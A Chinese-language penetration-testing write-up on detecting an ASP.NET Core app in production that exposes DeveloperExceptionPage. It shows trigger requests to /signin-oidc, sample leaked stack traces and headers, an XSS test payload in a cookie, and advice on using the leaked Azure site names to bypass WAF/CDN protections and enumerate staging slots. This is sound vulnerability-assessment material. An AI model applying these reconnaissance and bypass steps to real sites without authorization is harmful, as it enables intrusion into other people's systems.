# ASP.NET Core 生产误开 DeveloperExceptionPage —— 判定与复现

## 0. 一句话
生产 ASP.NET Core 应用把 `DeveloperExceptionPageMiddleware` 留在了请求管线里，匿名访问会抛异常的入口（`/signin-oidc`）
即返回 500 + 完整 .NET 堆栈 + 服务端收到的全部请求头；Azure App Service 托管时还带出站点名与默认 azurewebsites 域名。

## 1. 前置条件
- `Server: Kestrel`，无 `Microsoft-IIS` / `X-AspNet-Version`（说明是 ASP.NET Core 自托管，不是 .NET Framework WebForms）。
- 应用以 **Development** 环境运行（`ASPNETCORE_ENVIRONMENT=Development` 未在发布配置中被覆盖）。
- 有一个不需要凭据、但会抛未处理异常的入口。最省事的几个：
  - OIDC/OAuth 回调：`/signin-oidc`（缺 `state` 直接抛 `AuthenticationFailureException`）
  - 其它远程认证回调：`/signin-microsoft`、`/signin-google`、`/signin-okta`
  - 任意动态页 + 畸形参数 / 超长查询串 / 类型不匹配的查询参数

## 2. 二进制/纯文本形态（最快定性）

```
GET /signin-oidc HTTP/1.1
Host: <TARGET_HOST>
Accept: */*
User-Agent: Mozilla/5.0
```

回显：

```
HTTP/1.1 500 Internal Server Error
Content-Type: text/plain; charset=utf-8
Server: Kestrel
Content-Length: 1445

Microsoft.AspNetCore.Authentication.AuthenticationFailureException:
    OpenIdConnectAuthenticationHandler: message.State is null or empty.
   at Microsoft.AspNetCore.Authentication.RemoteAuthenticationHandler`1.HandleRequestAsync()
   at Microsoft.AspNetCore.Diagnostics.StatusCodePagesMiddleware.Invoke(HttpContext context)
   at Microsoft.AspNetCore.Diagnostics.DeveloperExceptionPageMiddlewareImpl.Invoke(HttpContext context)

HEADERS
=======
Host: <TARGET_HOST>
X-ARR-LOG-ID: <uuid>
CLIENT-IP: <调用方IP>:<port>          # 这是"你"的 IP，不是服务器内网 IP
DISGUISED-HOST: <TARGET_HOST>
X-SITE-DEPLOYMENT-ID: <站点名>
WAS-DEFAULT-HOSTNAME: <站点名>.azurewebsites.net
X-Original-URL: /signin-oidc
```

三条判据同时成立即确认：
1. `HTTP/1.1 500` + `Server: Kestrel` + `text/plain`；
2. 堆栈里出现 `DeveloperExceptionPageMiddlewareImpl.Invoke`；
3. 堆栈之后有 `HEADERS` 段，逐条回显服务端收到的请求头。

## 3. HTML 完整开发者页（证明 Development + 拿全量分栏）

```
GET /signin-oidc HTTP/1.1
Host: <TARGET_HOST>
Accept: text/html,application/xhtml+xml
```

回显：`HTTP/1.1 500`、`Content-Type: text/html; charset=utf-8`、体积约 20KB（实例 20247B），
`<title>Internal Server Error</title>`，页面含 **Cookies / Headers / Queries** 三个折叠区，
以及调用栈和（若 PDB/source link 在）源码片段。

同一应用的自定义错误页通常也并存：
`GET /Error` → 200、`text/html`、`<title>Error - <产品名></title>` + "ID de solicitud: 00-<trace-id>…"
这不是矛盾，而是「正式错误页 + 开发者页」双注册的典型表现。

## 4. 反射 XSS 排除（决定定级）

```
GET /signin-oidc HTTP/1.1
Host: <TARGET_HOST>
Accept: text/html
Cookie: x=<script>alert(1)</script>
```

回显中该值以 `&lt;script&gt;alert(1)&lt;/script&gt;` 形式出现 → 已 HTML 编码 → **不构成反射 XSS**，
本条按信息泄露定 **low**。若原样输出才升级。

## 5. 泄露内容怎么用
- `X-SITE-DEPLOYMENT-ID` + `WAS-DEFAULT-HOSTNAME` → 得到真实 `<site>.azurewebsites.net` 域名和站点名。
  直接请求默认 azurewebsites 域名、并枚举 `-staging` / `-test` / 槽位后缀与同名资源，
  常能绕过绑在自定义域上的前置 WAF/CDN。
- 堆栈中的命名空间、类名、方法名 → 反推隐藏 Controller/Action、认证处理器与配置类，用于目录与参数枚举。
- `X-Original-URL` / `DISGUISED-HOST` / `X-ARR-LOG-ID` → 确认前置网关（ARR）的路径改写规则，
  为路径归一化绕过打基础。
- 明确不要把 `CLIENT-IP` 当内网信息：它回显的是请求发起方的 IP:Port。

## 6. 失败与误判
| 现象 | 含义 / 处置 |
|---|---|
| 500，但只有 "An error occurred while processing your request." + Request ID | Production 模式，无开发者页；换触发器基本无效，收手 |
| `/signin-oidc` 404 或 302 | 该应用未挂 OIDC 回调；改试其它 `/signin-*`，或对任意动态页制造未处理异常 |
| 固定长度 HTML 拦截页、无源站头 | 请求没到源站（Front Door / App Gateway / F5）；换直连、换地域出口、试默认 azurewebsites 域名 |
| 403 / 429 | 降速：单线程、≥2s 间隔、只读 GET |
| 本机挂代理后拿到异常页 | 代理错误页冒充目标页；curl 加 `--noproxy '*'` 重来 |

## 7. 边界
泄露的是堆栈与请求头，不含密钥、连接串、环境变量。单点价值中等，
但它是「内部端点/类名/部署标识」的地图，适合作后续攻击面的起点而非终点。